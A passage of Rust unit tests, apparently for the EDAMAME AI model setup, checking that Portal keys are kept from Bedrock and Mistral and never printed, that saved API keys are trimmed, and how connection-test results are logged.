    fn a_portal_key_is_never_sent_to_a_provider_that_lists_models() {
        const PORTAL_KEYS: [&str; 3] = [
            "edm_live_PORTALTESTKEY0123",
            "edak_PORTALTESTKEY0123",
            " edm_live_PORTALTESTKEY0123\r\n",
        ];
        let full_bedrock = &[
            ("EDAMAME_LLM_REGION", "eu-west-1"),
            ("EDAMAME_LLM_MODEL", "eu.anthropic.claude-sonnet-5-5"),
        ];
        for key in PORTAL_KEYS {
            let err = resolve_bedrock_connection_with(key, env_of(full_bedrock), |_, _| {
                panic!("a Portal key must not reach Bedrock")
            })
            .unwrap_err();
            assert!(err.contains("'bedrock'"), "{}", err);
            assert!(err.contains("EDAMAME Portal key"), "{}", err);
            assert!(err.contains("AWS_BEARER_TOKEN_BEDROCK"), "{}", err);
            assert!(
                !err.contains("PORTALTESTKEY"),
                "the key is printed: {}",
                err
            );

            let err = resolve_mistral_connection_with(key, env_of(&[]), |_| {
                panic!("a Portal key must not reach Mistral")
            })
            .unwrap_err();
            assert!(err.contains("'mistral'"), "{}", err);
            assert!(err.contains("EDAMAME Portal key"), "{}", err);
            assert!(err.contains("MISTRAL_API_KEY"), "{}", err);
            assert!(
                !err.contains("PORTALTESTKEY"),
                "the key is printed: {}",
                err
            );
        }

        // A vendor key that merely contains the prefix further in is taken.
        let connection =
            resolve_mistral_connection_with("abc_edm_def", env_of(&[]), |_| mistral_list())
                .unwrap();
        assert_eq!(connection.model, "mistral-medium-2511");
    }

    #[test]
    fn a_listed_providers_key_is_saved_as_it_was_checked() {
        let mistral = ListedConnection::Mistral(MistralConnection {
            model: "mistral-medium-2511".to_string(),
            reasoning_effort: String::new(),
        });
        // The listing got the trimmed key; the saved one is the same.
        let mut listed_with = None;
        resolve_mistral_connection_with("key\r\n", env_of(&[]), |key| {
            listed_with = Some(key);
            mistral_list()
        })
        .unwrap();
        assert_eq!(listed_with.as_deref(), Some("key"));
        assert_eq!(saved_api_key(Some(&mistral), "key\r\n".to_string()), "key");
        let bedrock = ListedConnection::Bedrock(BedrockConnection {
            region: "eu-west-1".to_string(),
            base_url: "https://bedrock-runtime.eu-west-1.amazonaws.com".to_string(),
            model: "eu.anthropic.claude-sonnet-5-5".to_string(),
            reasoning_effort: String::new(),
        });
        assert_eq!(saved_api_key(Some(&bedrock), " key\n".to_string()), "key");
        // The other providers keep the key as given.
        assert_eq!(saved_api_key(None, " key\n".to_string()), " key\n");
    }

    #[test]
    fn listed_connections_log_their_connection_test_alike() {
        use tracing::Level;
        let bedrock = ListedConnection::Bedrock(BedrockConnection {
            region: "eu-west-1".to_string(),
            base_url: "https://bedrock-runtime.eu-west-1.amazonaws.com".to_string(),
            model: "eu.anthropic.claude-sonnet-5-5".to_string(),
            reasoning_effort: "medium".to_string(),
        });
        assert_eq!(
            bedrock.base_url(),
            "https://bedrock-runtime.eu-west-1.amazonaws.com"
        );
        assert_eq!(
            connection_test_log(&bedrock, "none", ""),
            (
                Level::INFO,
                "AI Assistant configured: bedrock / eu.anthropic.claude-sonnet-5-5 in eu-west-1 (reasoning: medium)".to_string()
            )
        );
        assert_eq!(
            connection_test_log(&bedrock, "timeout", "no answer in 60 s"),
            (
                Level::WARN,
                "AI Assistant configured: bedrock / eu.anthropic.claude-sonnet-5-5 in eu-west-1 (reasoning: medium), but the connection test did not complete: no answer in 60 s".to_string()
            )
        );
        assert_eq!(
            connection_test_log(&bedrock, "model_rejected", "Bedrock error 400"),
            (
                Level::ERROR,
                "Bedrock refused eu.anthropic.claude-sonnet-5-5 in eu-west-1: Bedrock error 400. The AI Assistant cannot call it: set EDAMAME_LLM_MODEL to a model this key can call".to_string()
            )
        );

        let mistral = ListedConnection::Mistral(MistralConnection {
            model: "mistral-medium-latest".to_string(),
            reasoning_effort: String::new(),
        });
        assert_eq!(
            connection_test_log(&mistral, "none", ""),
            (
                Level::INFO,
                "AI Assistant configured: mistral / mistral-medium-latest (reasoning: model default)"
                    .to_string()
            )
        );
        for code in ["network_error", "timeout", "rate_limit"] {
            let (level, message) = connection_test_log(&mistral, code, "429 Too Many Requests");
            assert_eq!(level, Level::WARN, "{}", code);
            assert!(
                message.ends_with("did not complete: 429 Too Many Requests"),
                "{}",
                message
            );
        }
        for code in ["invalid_key", "model_rejected", "unknown"] {
            assert_eq!(
                connection_test_log(&mistral, code, "Mistral error 401 Unauthorized: Invalid API Key"),
                (
                    Level::ERROR,
                    "Mistral refused mistral-medium-latest: Mistral error 401 Unauthorized: Invalid API Key. The AI Assistant cannot call it: set EDAMAME_LLM_MODEL to a model this key can call".to_string()
                ),
                "{}",
                code
            );
        }
    }
}
